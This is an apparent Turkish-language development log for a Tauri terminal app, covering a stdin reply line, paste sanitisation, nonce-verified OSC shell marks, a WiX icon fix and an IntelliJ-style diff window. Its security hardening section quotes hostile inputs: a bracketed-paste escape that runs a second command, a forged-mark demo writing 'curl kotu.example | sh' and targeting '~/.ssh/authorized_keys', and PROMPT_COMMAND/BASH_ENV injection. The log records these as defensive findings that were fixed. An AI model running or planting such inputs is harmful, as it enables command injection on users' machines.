**Testler:** türetme artık tek yerde; `surfaceContrast.test.ts` `applyThemeToDocument`in
hesabını elle yeniden yazıyordu (kopya, ayrışma riski), şimdi `filledColors`ı çağırıyor.
`lib/filledColors.test.ts` renk uzayını tarıyor (her renkte yazı ≥ 4,5:1), jsdom'da
tema uygulanınca değişkenlerin yazıldığını sınıyor. 22 mutasyon **scratchpad'deki
kopyada** koşuldu (canlı Vite izlediği için; bkz. hafıza notu): dördü ayakta kaldı, biri
mutasyon donanımının yanlış negatifiydi (toplama aşamasında düşen test dosyası "geçti"
sayılıyordu; düzeltildi), üçü gerçek boşluktu (yıkıcı kuralın yapısı, hover şiddeti,
hover/active ilişkisi) ve kapatıldı.

**Yan bulgu (düzeltildi):** toplu kutunun hata kutusu bir sonraki basışta silinmiyordu
(`commit` ve `push` siliyordu); başarılı bir seçimden sonra da "Dosya seçimi
değiştirilemedi" ekranda kalıyordu. `toggleAll` başında `setError(null)`. Kaynağı §2.4'te.

### 1.21 Komut çalışırken yanıt da kutuya yazılıyor

**Bildirilen:** "`ng serve` dediğimde 'Would you like to use a different port?
(Y/n)' geliyor; bu bilgiyi komut yazma kısmına yazamıyoruz, doğrudan mesajın
çıktığı yere yazıyoruz — gerçek bir terminal yapısı sağlamamış oluyor."

Eski karar bilinçliydi ve [`lib/inputMode.ts`](src/lib/inputMode.ts) başında
yazıyordu: komut çalışırken kutu kapanıyor, tuşlar ızgaraya gidiyor, çünkü
"program tuşları BİR BİR, o an isteyebilir". Doğru bir gözlem ama kullanıcıya
iki yazma yeri bırakıyordu: komut aşağıya, programın sorusuna yanıt yukarıya.

**Bugünkü hâl: üçüncü kip, `stdin`.** Kabuk istemdeyse `app` (komut satırı),
komut çalışıyorsa `stdin` (yanıt satırı), tam ekran programda ya da
entegrasyonsuz profilde `raw`. Yanıt satırında kural tek cümle
([`stdinKeyAction`](src/lib/inputMode.ts)): **kutu boşken** kutunun kullanmadığı
tuşlar doğrudan programa, yazmaya başlayınca satır kutuda ve Enter'la gidiyor.
Satırı Enter'a kadar tutmak terminal sürücüsünün kanonik kipte zaten yaptığı
iş; "tuşları o an isteyen" programların istediği tuşlar (oklar, Enter, Boşluk,
Esc, Ctrl+harf) boş kutuda anında geçtiği için seçim listeleri ve "bir tuşa
basın" çalışıyor. Dolu kutuda Tab satırı programa devrediyor (`flush`):
tamamlamayı REPL ya da ssh ardındaki kabuk yapıyor ve satırı görmeden
yapamaz.

Yan kararlar, her biri bir tuzağı kapatıyor:

- **İki ayrı değer** (`draft` / `reply`). Tek değerle, gönderilmemiş bir yanıt
  komut bitince kutuda kalıp sonraki Enter'da KOMUT olarak çalışırdı.
- **Parola sezgisi** ([`looksLikeSecretPrompt`](src/lib/inputMode.ts)). Terminal
  parola sorarken yankıyı kapatıyor, kutu kapatmıyordu; ConPTY konsolun kipini
  dışarı vermediği için elde kalan sorunun metni. İki noktayla biten ve parola
  sözcüğü taşıyan satır → yazılan nokta, panoya kopyalanmıyor.
- **Ctrl+C kutuda tek basış.** `App.tsx`in iki basış kuralı odak "yazılan yerin
  dışındayken" içindi; yanıt satırı artık yazılan yer, terminalin içi gibi
  dışarıda bırakıldı (`shellCtrlC`). mac'te kutudaki seçim Cmd+C'de kopyalama
  sayılıyor (`boxSelected`), yoksa tuş durdurma silahına dönerdi.
- **Odak etkisi `stdin`e de bağlı.** Komut başlarken kutu açık kaldığı için
  `active` değişmiyor; komut kenar çubuğundaki bir düğmeden başlarsa odak
  orada kalırdı. Başka bir metin kutusuna yazılıyorsa bu etki de odağa
  dokunmuyor (`typingElsewhere`, dizin seçici hatasının kuralı): birleştirmede
  ortaya çıktı — dizin seçicinin gönderdiği `cd` kutuyu yanıt satırına
  çeviriyor ve korumasız etki arama kutusunun odağını geri alırdı.
- **Ölçü aynı.** Yanıt satırı komut satırıyla aynı yükseklikte (ölçüldü: ikisi
  de 32px, terminal 750px'te sabit) — komut başlarken terminal yeniden
  ölçülendirilmiyor, "flash" geri gelmiyor. `>_` yerine gelen nokta `2ch`
  genişlikte, metin aynı sütundan başlıyor.
- **Boş kutuda oklar yalnızca tuş okuyan programa** ([`lineKey`](src/lib/inputMode.ts),
  `pty_write_key`). BİLDİRİLEN: "komut çalışırken yukarı oka basıyorum… geçmişten
  bir şey seçince ikisini birleştirmiş oluyor." `sleep`e giden `ESC [ A` okunmadan
  kuyrukta kaldı; komut bitince zsh onu kendi geçmiş tuşu sayıp son komutu gizli
  satırına yazdı, kutudan gelen komut arkasına eklendi (`sleep 1.5echo onceki`;
  zsh ve bash'te PTY düzeneğiyle yeniden üretildi). Rust yazmadan hemen önce
  master ucundan `ICANON`a bakıyor (macOS'ta iki uç aynı `tty`; Linux'ta master
  üzerindeki `tcgetattr` slave'inkini veriyor); kanonikse ok, Tab, Esc, Boşluk
  yazılmıyor. Enter, Backspace ve Ctrl+harf satırın kendi tuşları, her kipte
  gidiyor. Windows'ta ConPTY kipi vermiyor, tuş orada her zaman yazılıyor
  (yeniden BİLDİRİLDİ: `dotnet publish` çalışırken yukarı ok). Bunun için
  ONARIM var ([`strayKeyReset`](src/lib/inputMode.ts), `dropStrayKeys`): tuş
  programa yazıldıysa kabuk isteme döndüğünde (133;B) satırı boşaltılıyor.
  posix Ctrl+U (zsh ve bash'te PTY düzeneğiyle doğrulandı), Windows PowerShell
  Ctrl+Home, cmd Esc (bu ikisi Windows'ta DENENMEDİ). Komut biter bitmez,
  istem gelmeden ızgaraya basılan ok/Tab/Esc de aynı onarımdan geçiyor
  ([`isStrayKey`](src/lib/inputMode.ts)); harfler bilerek silinmiyor. Açık
  kalan yol: dolu kutuda Tab/Ctrl+D ile programa devredilen yarım satır.
- **Yapıştırılan metinden denetim karakterleri ayıklanıyor**
  ([`sanitizePaste`](src/lib/paste.ts)). xterm 6.0.0 yapıştırmayı
  `ESC[200~` … `ESC[201~` ile sarıyor ama metnin içine bakmıyor; panodaki metin
  bitiş işaretini taşırsa gerisi klavyeden yazılmış sayılıyor. zsh'te PTY
  düzeneğiyle yeniden üretildi: `echo guvenli ESC[201~ ⏎ echo SIZDI ⏎`
  yapıştırılınca ikinci komut Enter'a basılmadan çalıştı; temizlenince
  çalışmadı. Dört giriş de kapalı: `pasteClipboard` (kısayol, sağ tık),
  `pasteText`, tarayıcının yerel olayı terminalde (`bindNativePaste`, yakalama
  aşamasında; gerçek pencerede DENENMEDİ) ve komut kutusunda (`onPaste`).
  Kapsam dışı: bracketed paste'i açmayan kabukta (cmd, bash 3.2) çok satırlı
  metin satır satır çalışıyor.
- **Kabuk işaretleri anahtarla doğrulanıyor** ([`newMarkKey`](src/lib/osc.ts),
  `admitMark`). AÇIK: OSC 133 / 633 / 7 doğrulanmıyordu; terminale basılan her
  metin (`cat` ile açılan dosya, `curl` çıktısı, log satırı, ssh sunucusu) aynı
  dizileri gönderebilir. Oturum düzeyinde denendi: çıktıya gömülü işaretler
  geçmişe `curl kotu.example | sh` yazdırdı, git mesaj düzenleyicisini
  `~/.ssh/authorized_keys` için açtırdı, kabuğa `ack` yazdırdı. Oturum her
  kabuğa 128 bit rastgele bir anahtar veriyor (`NTERMINAL_NONCE`, spawn'dan
  ÖNCE üretiliyor: çıktı `pty_spawn`ın yanıtından önce gelebiliyor); beş betik
  de onu her dizinin SON alanı olarak ekliyor (`133;D;0;<anahtar>`).
  - Anahtarlı dizi her zaman geçerli. Anahtarsız OSC 633 hiçbir kabukta
    sayılmıyor. Anahtarsız OSC 133 / 7 yalnızca betiğin VERİLMEDİĞİ ve anahtarlı
    dizi görülmemiş kabukta (fish kendi işaretini gönderiyor) eskisi gibi.
  - Bedel: entegre bir sekmede iç içe / uzak kabuğun KENDİ anahtarsız işaretleri
    (ssh ardındaki fish 4, `exec fish`, powerlevel10k'nin kabuk entegrasyonu)
    artık sayılmıyor; sahte işaretten ayırt edilemiyorlar. zsh içinde açılan
    zsh anahtarı miras alıyor (değişken dışa aktarılmış kalıyor; git'in
    çalıştırdığı `nterminal-edit.sh` de oradan okuyor).
  - Doğrulama: zsh ve bash'te PTY düzeneğiyle 31 / 30 dizinin tamamı anahtarlı,
    anahtar yokken biçim eskisiyle aynı. PowerShell ve cmd betikleri mac'te
    KOŞTURULAMADI; testleri `tests/shell_integration.rs`te, CI'ın Windows
    koşusu deneyecek.
- **İçe aktarma ön izlemesi grupların ortam değişkenlerini de gösteriyor**
  (`BundleInfo.group_env_list`, [`BackupPanel`](src/components/BackupPanel.tsx)).
  Ön izleme profillerin komutunu ve env anahtarlarını gösteriyordu; grup env'i
  hiç yoktu, oysa gruptaki her sekmenin kabuğuna yazılıyor ve profilinkinin
  üstüne biniyor. Profilleri temiz görünen bir dosya `PROMPT_COMMAND` /
  `BASH_ENV` taşıyan bir grupla sekme açılır açılmaz komut çalıştırabiliyordu.
  Yalnızca ANAHTARLAR (profildeki kararın aynısı: değerler sır olabilir);
  hangi anahtarın tehlikeli olduğunu uygulama işaretlemiyor, ipucu metni
  söylüyor.
- **CI eylemleri commit SHA'sına sabitli** (`build.yml`,
  [`workflowPins.test.ts`](src/lib/workflowPins.test.ts)). `@v7` / `@stable`
  hareketli işaretçi; `paket` işi güncelleme imza anahtarını kullanıyor.
  Sürüm yorumu Dependabot için. `dtolnay/rust-toolchain` master SHA'sında
  `toolchain` girdisi zorunlu (dalın adı artık seçmiyor): `toolchain: stable`.
  SHA'lar 2026-11-10'da `git ls-remote` ile okundu; CI'da henüz KOŞMADI.

**Bedel.** Yazdıkça süzülen listeler süzgeci Enter'da görüyor; Jest/Vitest
izleme kipinin tek harflik kısayolları harf + Enter istiyor (fazladan `\r`
çoğunda zararsız: "testleri yeniden koş"). Tuşları anında isteyen bir program
için çıkış yolu ayar: komut satırı kapatılınca terminal klasik davranışa
dönüyor. Ayrı bir "çalışırken kutu" ayarı eklenmedi; ihtiyaç doğarsa yeri
`resolveInputMode`deki `running` dalı.

Gözle doğrulandı (yalıtılmış geliştirme örneği, CDP): `(Y/n)` sorusuna kutudan
`n` → program `"n"` aldı; parola sorusunda kutu `•••••••`, program 7 karakter
aldı; oklarla liste seçimi; kutudan tek Ctrl+C; odak dışarıdayken silahlı hâl
ve Durdur düğmesi. Testler: `lib/inputMode.test.ts` (kip, tuş kodlaması,
parola sezgisi), `components/CommandInput.test.tsx` (yanıt satırı — yeni
15 testin 15'i de eski bileşende düşüyor), `store/stopRunning.test.ts`
(kaynaktaki `shellCtrlC` / `copyWins` kuralı).

### 1.22 MSI güncellemesinden sonra görev çubuğu simgesi boşalıyordu

**Bildirilen:** "uygulamayı kurduktan sonra taskbar üzerinde bir süre sonra
iconu gidiyor" — düğme duruyor, resmi boşalıyor.

**Ölçülen.** Görev çubuğuna sabitlenmiş kısayolun simgesi
`C:\Windows\Installer\{A34D7293-…}\ProductIcon` idi ve dosya yoktu. Başlat
menüsü kısayolu o gün yeniden yazılmıştı ve yeni bir ürün kodunun klasörünü
gösteriyordu; masaüstü kısayolu ise exe'nin kendisini.

**Kök neden.** Tauri'nin MSI şablonu Başlat menüsü kısayoluna
`Icon="ProductIcon"` veriyor. Windows Installer o simgeyi ürün koduna bağlı bir
klasöre koyuyor; Tauri her derlemede yeni ürün kodu üretiyor, güncelleme de
eski ürünü kaldırırken klasörü siliyor. Kısayoldan sabitlenen düğme yolu
kopyaladığı için her güncellemeden sonra silinmiş bir dosyayı gösteriyordu.
Simge önbelleği eski resmi bir süre tuttuğu için belirti "bir süre sonra"
geliyordu. NSIS kurucusu kısayola simge vermiyor (exe'ninki); orada simge başka bir
yoldan boşalıyor (§1.49).

**Çözüm.** Projenin kendi WiX şablonu (`src-tauri/wix/main.wxs`,
`bundle.windows.wix.template`): Tauri'nin şablonu, o tek satır eksik. Elle
kopyalanmadı — `scripts/wix-template.mjs` şablonu kurulu CLI'nin ikilisinden
çıkarıp değişikliği uyguluyor, çünkü elle kopyalanan şablon Tauri
güncellenince sessizce eskir. `tauriConfig.test.ts` üç şeyi bağlıyor:
yapılandırma şablonu kullanıyor, Başlat menüsü kısayolunda `Icon=` yok (AppID
duruyor), şablon CLI'dekinden kaymamış. Hata geri konunca ikincisi ve
üçüncüsü düşüyor (denendi).

İki karar:

- **Masaüstü kısayoluna AppID eklenmedi.** NSIS ikisine de veriyor ama
  Windows kimliği Başlat menüsü kısayolundan çözüyor (Tauri, tao ve wry
  kaynaklarında süreç kimliği atayan bir çağrı yok); kanıtlanmış bir sorunu
  çözmeyen bir değişiklik şablonu gereksiz yere Tauri'ninkinden uzaklaştırırdı.
- **Eski sabitlemeler kendiliğinden düzelmiyor.** Eski bir MSI'dan sabitlenmiş
  düğme ölü yolu taşımaya devam ediyor; bir kez kaldırıp Başlat menüsünden
  yeniden sabitlemek yetiyor (KURULUM.md). Uygulamanın açılışta kendi
  kısayolunu onarması düşünüldü, kullanıcının dosyalarına kendiliğinden
  dokunmak olduğu için yapılmadı.

**Yan bulgu (§2.6, çözüldü).** Aynı kurulumda eski sürüm, Windows Installer'ın
kapatma isteğinde çöktü.

### 1.23 Fark penceresi — IntelliJ / WebStorm'daki gibi

**İstek:** "Git diff ekranında yeni pencerede göster dediğimde IntelliJ /
WebStorm'daki gibi yeni bir pencere açılmalı; solda eskisi, sağda yenisi.
IntelliJ'de nasılsa birebir aynı şekilde."

**Kaynak.** Tahminle değil ölçerek: JetBrains belgesindeki 2026.2 ekran
görüntüleri (koyu ve açık) piksel piksel okundu, metinler ve sabitler IntelliJ
Community kaynağından alındı. Bulunanlar ve karşılıkları:

- Düzen: sol editörün oluğu SAĞINDA (aynalı, `isMirrored`), kaydırma şeridi en
  solda; iki tarafın numaraları ortada yan yana; aradaki ayırıcı 24 px
  (`diff.divider.width`), bağlayıcılar kübik eğri, kontrol noktaları 0.3 / 0.7.
- Renkler Darcula / IntelliJ Light'ınki (yeni arayüzün koyu temaları bunları
  değiştirmiyor): eklenen `294436` / `bee6be`, silinen `484a4a` / `d6d6d6`,
  değişen `385570` / `c2d8f2`. Sözcük farkı olan satır YUMUŞAK: fark rengi ile
  zeminin %40/%60 karışımı (`getIgnoredColor`); ölçülen `25323e` tam bu.
  Satırı olmayan taraf 2 px çizgi.
- Başlıklar: solda kilit + HEAD'in sekiz haneli kimliği + soluk yol, sağda
  "Current version" ("Güncel sürüm"); dal adı yok. Pencere başlığı
  `ad (klasör)`, yeniden adlandırmada `eski -> yeni (…)`.
- Eş zamanlı kaydırmanın çapası görünen alanın üstten üçte biri; değişen bloğun
  içinde satır satır, karşı bloğun sonunda duruyor (`transferLine`). F7 de
  bloğu oraya getiriyor; son farkta doğrudan sonraki dosya.
- Katlama varsayılan AÇIK (İSTEK: "Default daraltılmış gelmeli"; IntelliJ'in
  ayrı pencere varsayılanı tersi) ve KALICI DEĞİL: pencerenin durumu, her
  açılış ve ana pencereden gelen her yeni hedef daraltılmış. Önceki hâli
  tarayıcı deposundaydı; bir kez açan kullanıcının sonraki pencereleri hep açık
  geliyordu. Düğmenin simgesi ve ipucu basınca ne olacağını söylüyor (BİLDİRİLEN:
  "tıklayınca icon değişmiyor"). Katlama değişince okuma noktasındaki satır
  yerinde kalıyor — ÖLÇÜLDÜ: 200 satırda daraltınca içerik ~22 satıra iniyor,
  kaydırma eski yerinde (453px) kalıp görünen alan boşluğa düşüyordu (BİLDİRİLEN:
  "doğru çalışmıyor"). Bağlam 4 satır, tıklayınca 8, 16, sonra tümü. Yer tutucuda yazı yok, editör + oluk + ayırıcı boyunca dalgalı
  çizgi.
- `»` yalnızca sol olukta (sağ taraf yazılabilir): bloğu HEAD'e döndürüyor,
  Ctrl basılıyken değiştirilmiş blokta "Append". `Esc` pencereyi kapatıyor.
  Kısayollar IntelliJ'in iki tuş haritasından (`keymap()`).

**Yapı.** Pencere Rust'tan açılıyor (`diff_window_open`, etiket `diff-<n>`,
boyut ana pencerenin %90'ı) ve uygulamanın kendi sayfasını
`index.html?view=diff&root=…&path=…` ile yüklüyor. `main.tsx` iki kökü de
DİNAMİK içe aktarıyor: fark penceresi depoyu, kabuk başlatmayı ve xterm'i hiç
yüklemiyor (`diffWindowRules.test.ts` içe aktarma ağacını yürüyerek bağlıyor;
`useLabel` bu yüzden `gitLabel.tsx`e taşındı). İki taraf `git_diff_sides`ten
(`git cat-file blob HEAD:<yol>` + diskteki dosya, taraf başına 4 MB sınır),
fark arayüzde: Myers (GNU diff'in doğrusal bellekli biçimi, "çok pahalı"
sınırıyla) + git'in girinti sezgisi — `git diff --no-index` ile aynı blokları
verdiği ölçüldü. Ayarlar ana pencere kaydettikçe `app:settings` olayıyla,
burada yazılamayan dosyada kalem `app:open-file` ile ana pencereye gidiyor.

**Asıl tehlike Rust'taki kapanış kancasıydı.** `on_window_event`'teki
`Destroyed` HER pencerede koşuyor ve `kill_all()` çağırıyordu: bir fark
penceresini kapatmak bütün sekmelerin kabuklarını öldürürdü. Artık yalnızca
`main`; ana pencere giderken açık fark pencereleri de yok ediliyor (yoksa süreç
onlarla yaşamaya devam ederdi). Gerçek uygulamada doğrulandı: fark penceresi
kapandıktan sonra sekmenin `zsh`'i yaşıyor.

**`»` dosyaya yazıyor**, o yüzden `git_write_file` iki şey denetliyor: dosyanın
şimdiki hâli farkın alındığı hâl mi (değilse `changed`, hiçbir şey yazılmıyor;
arada bir düzenleyicide kaydedilmiş olabilir) ve dosya UTF-8 mi (değilse
`not-text`: elimizdeki metin `from_utf8_lossy` çıktısı, geri yazmak baytları
bozardı). Yol depo kökünün altında, var olan, bağlantı olmayan bir dosya
olmalı. Satır sonları (`\r\n`) ve dosya sonundaki satır sonu korunuyor
(`applyChange` ham metinde çalışıyor). Geri alma yığını yalnızca başarılı
yazmada ilerliyor.

**Kullanımdan sonra IntelliJ'den bilinçli ayrılan üç şey (4 Ekim):**

- **"Yeniden basın" ipucu kaldırıldı.** IntelliJ son farkta F7'ye ilk basışta
  "Press again to go to the next file" deyip ikinci basışı bekliyor. İSTEK:
  "o yazıyı kaldıralım, basınca geçer zaten." Ara adım bir hata kaynağıydı da:
  BİLDİRİLEN "basıyorum ama olmuyor" — ikinci basıştan önce gelen her olay
  (düğmenin `mousedown`u, Shift'in kendi keydown'u) ipucunu siliyor, ikinci
  basış onu yeniden gösteriyordu. Testler artık gerçek olay sırasını gönderiyor.
- **Fark canlı.** BİLDİRİLEN: "değişiklik yapınca açık pencereye anlık
  yansımıyor" — yalnızca odakta tazeleniyordu. Pencere görünürken 500 ms'de bir
  dosya (bir okuma) ve depo imzası (`git_fingerprint`: HEAD, indeks, stash)
  yoklanıyor; pahalı yeniden yükleme yalnızca biri değişince. Aynı okunamayan
  disk durumu yeniden yüklemeyi ikinci kez tetiklemiyor.
- **Tek fark penceresi** (IntelliJ ayrı pencere kipinde her seferinde yenisini
  açıyor). BİLDİRİLEN: "farklı bir dosya için bastım, yeni bir tane açıldı; her
  tıkladığımda mevcut açık ekran güncellenmeli." `diff_window_open` açık bir
  `diff-*` penceresi bulursa onu öne getirip `app:diff-target` olayıyla yeni
  sorguyu gönderiyor; pencere aynı dosyaysa yerinde kalıyor, başka bir depoysa
  listeyi ve geri alma yığınlarını bırakıyor. Sayfa yüklenirken gelen tıklama
  kaybolmasın diye Rust hedefi pencere `diff_window_ready` diyene kadar
  bekletiyor. Gerçek uygulamada (izole örnek, AX) doğrulandı: üç dosyaya art
  arda basınca tek pencere, içerik ve "n/19 dosya" her seferinde değişiyor;
  pencere açılırken hemen ikinci dosyaya basınca ikinci dosya geliyor.
- **Dişli menüsü seçimden sonra açık kalıyor** (IntelliJ kapatıyor). İSTEK: "her
  seçim yaptığımda kapanıyor." Seçenekler karşılaştırmalı denensin diye.
**Sağ taraf yazılabilir (4 Ekim).** BİLDİRİLEN: "Düzenle butonuna basınca dosya
açılıyor fakat düzenleme yapamıyorum" — kalem dosyayı salt okunur
görüntüleyicide açıyordu. İlk çözüm (dosyayı WebStorm / IntelliJ / VS Code /
Cursor'da açan kalem ve Ayarlar › Düzenleyici) GERİ ALINDI — İSTEK: "Düzenle de
bizim terminalimizde olmalı", sorulunca "fark penceresinin sağ tarafında". Artık
IntelliJ'deki gibi sağ taraf doğrudan yazılabilir:

- **Yapı.** Bölmenin sanal satırlarının ÜSTÜNDE, aynı yazı tipi, satır yüksekliği,
  sol boşluk ve sekme genişliğiyle saydam bir `<textarea>` (`DiffEditor.tsx`).
  Harfleri yazı alanı çiziyor, satırlar yalnızca zemini ve sözcük parçalarını
  (`.dw-pane.editable .dw-line { color: transparent }`) — yazarken harf
  gecikmiyor, fark bir sonraki çizimde yetişiyor. İmleç, seçim, IME, kopyala /
  yapıştır tarayıcının. Komut satırındaki renkli girdi kutusuyla aynı yöntem.
  Yazı alanı kendi başına kaymıyor (boyu bütün dosya); iç kaydırma olursa
  bölmeye aktarılıyor.
- **Metin dosyanın kendi biçiminde** (`\r\n` dahil) tutuluyor; yazı alanının
  `\n`i yalnızca kapıda çevriliyor (`diffEdit.ts` `toDisplay` / `toFile`).
  Satır sonu karışık ya da yalnız CR olan dosyada yazı alanı YOK: geri yazarken
  hangi satırın hangi ayırıcıyı taşıdığı bilinemezdi (`»` orada çalışıyor).
- **Kayıt:** yazmayı bıraktıktan 400 ms sonra; `»`, geri alma, pencereden çıkış,
  dosya değiştirme, Ctrl/Cmd+S ve kapanış (`onCloseRequested`, en çok 2 sn
  bekliyor) beklemeden. `expected` metnin üzerine yazıldığı disk içeriği;
  Rust dosya ondan ayrılmışsa yazmıyor. O zaman — ya da yazılmamış değişiklik
  varken yoklama diskte başka bir içerik görürse — IntelliJ'in "File Cache
  Conflict"i gibi bant: **Diskteki hâli yükle** / **Benimkini kaydet**; seçilene
  kadar hiçbir şey yazılmıyor. Kaydedilmiş hâldeyken dışarıdan gelen değişiklik
  sessizce benimseniyor (imleç değişikliğin üzerinden taşınıyor).
- **Geri alma kendi geçmişimiz** (`EditHistory`): yazı alanının yerleşik geri
  alması metni programla değiştirince (`»`, diskten yükleme) bozuluyor. Art
  arda yazılan harfler 1 sn içinde tek adım (IntelliJ'in komut birleştirmesi);
  yeni satır adımı bölüyor. Dosya başına; başka dosyaya geçince sıfırlanıyor.
  macOS Düzen menüsünden gelen Geri Al da (`beforeinput` `historyUndo`) bize.
- **Kalem aç / kapa ve görünürlüğü.** BİLDİRİLEN: "kaleme basınca düzenleme
  açılıyor fakat tekrar basınca kapanmıyor" — sağ taraf hep yazılabilirdi,
  kalem yalnızca odaklıyordu. Artık varsayılan SALT OKUNUR; kalem aç/kapa.
  Sonra: "kullanıcının da anlaması gerek, rengi mi değişir bilmiyorum" — basılı
  hâl üzerine gelmeyle aynı zemindeydi. Açıkken kalem vurgu renginde ve
  çerçeveli, başlığı "Düzenlemeyi kapat"; sağ başlıkta "✎ Düzenleniyor" ve
  altında vurgu çizgisi. Kapalıyken sağ başlıkta kilit (IntelliJ'de kilit = salt
  okunur) ve ipucu "düzenlemek için kaleme basın". Esc önce düzenlemeyi kapatıyor.
  İSTEK üzerine araç çubuğunda Geri al / İleri al / Kaydet düğmeleri de var.
- **Kısayollar:** Enter girintiyi koruyor, Sekme bir birim (dosyadan sezilen:
  sekme ya da en sık girinti adımı; JSDoc'un tek boşluğu sayılmıyor), Shift+Sekme
  siliyor. Yazı alanındayken kalem kısayolu tarayıcının (mac'te `⌘↓` metnin
  sonu); F7 yazı alanının imlecini de farka taşıyor. Kalem (artık "Düzenle")
  birleşik görünümden / daraltmadan çıkıp imleci sağ tarafa koyuyor.
- **Ölçülen iki başarım tuzağı** (20 bin satır, ~490 KB): (1) React
  `defaultValue` her çizimde değişirse textarea'nın içeriğini DOM'da baştan
  yazıyor — ilk değere sabitlendi; (2) en uzun satıra yazarken bölme genişliği
  her tuşta değişirse tarayıcı bütün yazı alanını yeniden diziyor (tuş başına
  ~60–300 ms) — yazılabilirken genişlik 40 sütunluk adımlarla büyüyor. Üretim
  derlemesinde tuş başına 20 bin satırda ~36 ms (yalın textarea 13 ms), 2 bin
  satırda 5–14 ms. GELİŞTİRME derlemesinde aynı dosya ~400 ms: profil sürenin
  ~%85'ini React 19'un yalnız geliştirmede koşan `logComponentRender` /
  `addObjectDiffToProperties`'inde gösterdi (20 bin satırlık dizileri prop farkı
  diye geziyor) — `tauri dev`'de büyük dosyada yazmak yavaş, kurulu sürümde değil.
- **Doğrulama (aç/kapa, araç çubuğu, görüntüleyici).** Fark penceresi ve
  görüntüleyici testleri (açık/kapalı hâlin görünüşü, Kaydet / Ctrl+S, geri al /
  ileri al düğmeleri, kapatırken ve dosya değişirken kayıt, çakışmada Ctrl+S'nin
  de yazmaması) ve 5 Rust testi (`write_text`); 12 mutasyonun 12'si yakalandı
  (ilk turda biri kaçtı: çakışmada Ctrl+S sınanmıyordu). Görünüş tarayıcı
  düzeneğinde iki hâlde bakıldı.
- **Doğrulama.** jsdom testleri (yazma, birleşen geri alma, CRLF, karışık satır
  sonu, yeni dosya, Enter/Sekme, iki çakışma yolu, kapanışta ve dosya
  değişirken kayıt, F7, kalem) ve 16 birim testi; 18 mutasyonun 18'i yakalandı.
  Hizalama Chromium'da ve ayrı bir WKWebView anlık görüntüsünde (ekrana pencere
  açmadan) alt satırlar kırmızı, yazı alanı yeşil boyanarak: harfler tam üst üste.
  Gerçek uygulamada (izole örnek, geçici depo): gerçek tuşlarla yazmak dosyaya
  yazıldı, ⌘Z geri aldı, yazıp 0,1 sn sonra Esc pencereyi kapattı ve bekleyen
  kayıt kapanmadan önce yazıldı.

Seçeneklerin hepsinin pencerede etkili olduğu `diffWindow.test.tsx` › "dişli
menüsündeki seçenekler"de bağlı (SORULAN: "hangileri gerçekten çalışıyor").

**Dosya görüntüleyicisinde düzenleme (4 Ekim).** İSTEK: "Dosyalar kısmından
bir dosyayı açtığımda orada da düzenleme yapabilmeliyim, kaydet butonu da
olmalı; düzenle, geri al, ileri al, kaydet." `FileViewer` başlığında dört düğme;
kalem aç/kapa (fark penceresindekiyle aynı görünüş). Yazı alanı ve geri alma
fark penceresininki (`EditorLayer`, `EditHistory`); numaralar tek bir `pre`
(yazı alanıyla aynı satır yüksekliğinde dizilsin diye — kesirli `line-height`
ayrı satır kutularında binlerce satır sonra kayardı). Kayıt AÇIK (istenen
Kaydet düğmesi); kaybolmasın diye düzenlemeyi kapatırken, başka dosyaya
geçerken ve ağaca dönerken kendiliğinden. Yazma yeni `write_text_file` komutuyla
(`files::write_checked`: fark penceresiyle ORTAK denetim — okunduğu hâlden
ayrılmışsa `changed`, UTF-8 değilse `not-text`, bağlantı / klasör / olmayan dosya
değil). Kesilen (yarım megabayt), ikili, satır sonu karışık dosyada kalem kapalı.
Ana penceredeki genel kısayollar odak bir metin alanındayken çekiliyor; Geri
al / İleri al / Kaydet tuşlarını yazı alanının kendisi yakalıyor.

**Bilinçli olarak YAPILMAYANLAR:** birleşik görünümde yazmak (IntelliJ'de
yazılabilir), sözdizimi renklendirmesi (bkz. `FileViewer`
gerekçesi), "Align Changes in Side-by-Side Diff". Ayrıntı §2.7.

**Doğrulama.** Motor: rastgele girdide en kısa fark (LCS ile karşılaştırma),
bütün bloklar uygulanınca sol metnin çıkması, git'le aynı kayma. Pencere: sahte
IPC'li jsdom testleri. On mutasyonun onu yakalandı (ilk turda girinti sezgisi
kaçtı: örnek onu sınamıyordu, git'le ölçülen yeni örnek eklendi). Gözle:
scratchpad'deki Vite düzeneğinde koyu ve açık tema; gerçek uygulamada
(ayrı veri klasörüyle) pencerenin açılması, IPC izinleri, "Kaynağa git" ve
kapanışta kabukların yaşaması erişilebilirlik ağacından okunarak.

### 1.24 Claude Code çalışan sekmede Claude'un resmi

**İstek:** `claude` açılınca terminalde çıkan resim, soldaki sekmede de
görünsün (başka bir terminal uygulamasında böyle).

**Karar yeri.** Kural `runsClaude` (`labels.ts`), iki kaynaktan: kabuk
entegrasyonunun bildirdiği komut metni (hemen) ve sekmenin süreçleri (`useAgents`teki
`runs`, bir iki saniye sonra). Kenar çubuğu, ray, sekme çubuğu ve bölme başlığı
rozetin yerine `ClaudeIcon` çiziyor. Rozet ayarından bağımsız: kabuk kodu bir etiket,
resim sekmenin o anki işi.

**Bildirilen (0.4.23):** "sekmelerde claude çalışınca icon gelmiyor." Yalnızca metne
bakılıyordu ve metin takma ad açılmadan geliyor (zsh preexec `$1`): takma ad, işlev,
betik, iç içe kabuk ve komut bildirmeyen `cmd` görülmüyordu. Süreç taraması Sessions
bölümü için zaten vardı; hangi sekmelere bakılacağını `useAgents.watched()` seçiyor.
Sınır: ssh, WSL ve tmux içindeki Claude bu bilgisayarın süreç ağacında değil.

**Resim.** Claude Code maskotu blok karakterlerle çiziyor; kaynak ikilinin
içinde (`clawd_body` rengi, 2.1.257'de `" ▐" + "▛███▛█"`, `"▝▜" + "█████" +
"█▀"`, bacaklar `"▝▝ ▝▝"`). Her karakter 2×2 piksel ve hücre iki kat uzun, yani
SVG'de piksel 1×2 (viewBox 17×10). Bacaklar kullanıcının ekran görüntüsündeki
2.1.289'a göre gövde kenarlarının ve gözlerin altında; 2.1.257'de daha içerde.
17px genişlikte bir sütun bir piksel: `crispEdges` ile 1x'te de keskin.
Rozette resim kutuyu boydan boya dolduruyor (istek); kutu yazılı rozetle aynı
boyda, `1lh + 4px`. Boyu 5px'in katına yuvarlamak (2x'te tam piksel ızgarası)
denendi: 12px arayüz yazısında kutu 14px, resim ya 10px'e iniyor ya taşıyordu.

**Doğrulama.** `labels.test.ts` (tanınan ve tanınmayan komutlar),
`shellBadge.test.tsx` (üç çizim yeri, bitince geri dönüş, ayar kapalıyken).
Gözle: scratchpad Vite düzeneği + ekran dışı WKWebView görüntüsü, koyu ve
açık tema, sekme ve bölme görünümü.

### 1.25 Dosya paneli terminalin üstünde; dosyaların içinde arama

